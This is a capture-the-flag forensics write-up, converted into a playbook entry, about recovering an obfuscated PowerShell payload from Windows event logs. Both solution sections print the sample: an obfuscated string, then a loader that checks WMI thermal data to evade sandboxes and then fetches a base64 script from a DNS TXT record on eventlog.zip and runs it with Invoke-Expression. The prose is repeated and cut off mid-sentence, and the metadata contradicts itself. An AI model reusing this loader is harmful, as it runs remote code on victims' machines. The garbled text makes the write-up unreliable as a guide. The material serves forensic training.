---
id: challenge-texas-chainsaw-massacre-tokyo-drift-forensics-323-solves-50-points-9a40d5
name: Texas Chainsaw Massacre: Tokyo Drift (forensics, 323 solves, 50 points)
description: Use Gigasheet to open and view the EVTX file. There was too much info to sift through so I downloaded the info to a .csv file. Looking through all of the entries I found the install of the game and found a long hex string. The string converts to : I spent a ton of time manually de-obfuscating the code and ended up with gibberish each time. I ran across PowerDecode and downloaded to try this in another way. Using PowerDecode we get: Run Resolve-DnsName eventlog.zip -Type txt in powershell to get a base64 string. It turns out John Hammond owns the domain eventlog.zip and it's actually a real web
category: web
triggers: [texas chainsaw massacre tokyo drift forensics 323 solves 50 , general, unknown, texas, chainsaw, massacre, tokyo, drift, forensics, solves]
tools: [strings, file, john]
artifacts: [.zip]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: joannebiltz-ctf-writeups-7c9d7cad13e5
source_type: challenge
version: 1.0.0
level: advanced
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Texas Chainsaw Massacre: Tokyo Drift (forensics, 323 solves, 50 points)

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `joannebiltz-ctf-writeups-7c9d7cad13e5.json` (`TECH-3FC40CC5ACE02ECE`)
**Source validation:** `imported`

## When to use

- Texas Chainsaw Massacre: Tokyo Drift (forensics, 323 solves, 50 points)
- general
- Unknown

## Steps

### 1. Solution

Use Gigasheet to open and view the EVTX file. There was too much info to sift through so I downloaded the info to a .csv file. Looking through all of the entries I found the install of the game and found a long hex string. The string converts to : I spent a ton of time manually de-obfuscating the code and ended up with gibberish each time. I ran across PowerDecode and downloaded to try this in another way. Using PowerDecode we get: Run Resolve-DnsName eventlog.zip -Type txt in powershell to get Documented artifact: (('. ( ZT6ENv:CoMSpEc[4,24,'+'25]-joinhx6hx6)( a6T ZT6( Set-variaBle hx6OfShx6 hx6hx6)a6T+ ( [StriNg'+'] [rEGeX]::mAtcheS( a6T ))421]RAhC[,hx6fKIhx6eCALPeR- 93]RAhC[,)89]RAhC[+84]RAhC[+98]RAhC[( EcalPeRC- 63]RAhC[,hx6kwlhx6EcalPeRC- )hx6)bhx6+hx60Yb0Yhx6+hx6niOj-]52,hx6+hx642,hx6+'+'hx64[cehx6+hx6phx6+hx6SMoC:Vnhx6+hx6ekwl ( hx6+hx6. fKI ) (DnEOTDAhx6+hx6ehx6+hx6r.)} ) hx6+'+'hx6iicsA:hx6+hx6:]GnidOcNhx6+hx6e.hx6+hx6Thx6+hx6xethx6+hx6.hx6+hx6METsys[hx6+hx6 ,_kwhx6+h'+'x6l (R

### 2. Solution (command 2)

Use Gigasheet to open and view the EVTX file. There was too much info to sift through so I downloaded the info to a .csv file. Looking through all of the entries I found the install of the game and found a long hex string. The string converts to : I spent a ton of time manually de-obfuscating the code and ended up with gibberish each time. I ran across PowerDecode and downloaded to try this in another way. Using PowerDecode we get: Run Resolve-DnsName eventlog.zip -Type txt in powershell to get Documented artifact: try {$TGM8A = Get-WmiObject MSAcpi_ThermalZoneTemperature -Namespace "root/wmi" -ErrorAction 'silentlycontinue' ; if ($error.Count -eq 0) { $5GMLW = (Resolve-DnsName eventlog.zip -Type txt | ForEach-Object { $_.Strings }); if ($5GMLW -match '^[-A-Za-z0-9+/]*={0,3}$') { [System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String($5GMLW)) | Invoke-Expression } } } catch { }

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
